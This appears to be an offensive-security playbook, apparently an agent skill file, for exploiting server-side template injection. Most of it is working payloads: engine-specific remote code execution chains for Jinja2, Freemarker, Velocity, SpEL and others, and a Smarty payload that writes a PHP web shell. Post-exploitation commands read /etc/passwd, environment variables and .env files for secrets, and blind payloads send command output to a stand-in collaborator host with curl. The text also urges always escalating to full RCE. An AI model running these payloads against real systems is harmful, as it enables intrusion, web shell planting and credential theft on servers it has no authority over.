# Server-Side Template Injection (SSTI)

## Trigger
Load when target accepts user input that might be rendered by a template engine — name fields, email subjects, PDF generators, preview features, custom report templates, error messages that echo input.

## Phase 1 — Detection
```
# Universal polyglot — triggers in Jinja2, Twig, Freemarker, Mako, Smarty, Velocity
{{7*7}}          → 49 (Jinja2 / Twig)
${7*7}           → 49 (Freemarker / Velocity)
#{7*7}           → 49 (Ruby ERB / Mako)
<%= 7*7 %>       → 49 (ERB)
*{7*7}           → 49 (Spring SpEL)
{{7*'7'}}        → 7777777 (Jinja2 → 49 for Twig → fingerprints engine)
```

## Phase 2 — Engine Fingerprinting
```
# Jinja2 / Python
{{config}}                           → dumps Flask/Django config
{{config.items()}}
{{''.__class__.__mro__}}             → Python MRO visible

# Twig / PHP
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

# Freemarker / Java
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Velocity / Java
#set($x='')##
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('id'))

# Smarty / PHP
{php}echo `id`;{/php}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}

# Mako / Python
${''.__class__.__mro__[1].__subclasses__()}
```

## Phase 3 — RCE Escalation

### Jinja2 → RCE
```python
# Full chain via __subclasses__
{{''.__class__.__mro__[2].__subclasses__()}}
# Find index of subprocess.Popen or os._wrap_close

# Compact RCE (Python 3)
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{joiner.__init__.__globals__.os.popen('id').read()}}
{{namespace.__init__.__globals__.os.popen('id').read()}}

# Sandbox bypass via lipsum
{{lipsum.__globals__['os'].popen('id').read()}}
```

### Freemarker → RCE
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${product.getClass().forName("java.lang.Runtime").getMethod("exec","".class).invoke(product.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
```

### SpEL → RCE (Spring)
```
*{T(java.lang.Runtime).getRuntime().exec('id')}
*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.String).valueOf(new char[]{105,100})).getInputStream())}
```

## Phase 4 — Post-RCE Impact Proof
```bash
# Proof of execution (safe)
id ; whoami ; hostname ; uname -a

# Data exfil examples
cat /etc/passwd
env  # Leaks secrets, API keys, DB passwords
cat /proc/self/environ
find / -name "*.env" 2>/dev/null | head -10
```

## Phase 5 — Blind SSTI (No Output Reflected)
```
# Time-based detection
{{''.__class__.__mro__[2].__subclasses__()[N].__init__.__globals__['os'].system('sleep 5')}}

# Out-of-band via DNS
{{cycler.__init__.__globals__.os.popen('curl http://BURP-COLLAB/`id`').read()}}
${product.getClass().forName("java.net.URL").getConstructor("".class).newInstance("http://BURP-COLLAB/"+System.getProperty("user.name")).openConnection().connect()}
```

## Verification Gates
1. Confirm math evaluation (`{{7*7}}`  → `49`)
2. Fingerprint engine from response
3. Execute `id` via engine-specific chain
4. Confirm in report: exact injection point, engine, payload, output

## Severity
SSTI to RCE = **Critical** (CVSS 9.8+). Always escalate to full RCE proof if possible.

## Common Injection Points
- User profile name/bio fields
- Email templates ("Hello {{name}}")  
- PDF/invoice generation with user data
- Custom report/dashboard names
- Error pages that echo URL path or query params
- Search queries shown in results header
- Webhook/notification message templates
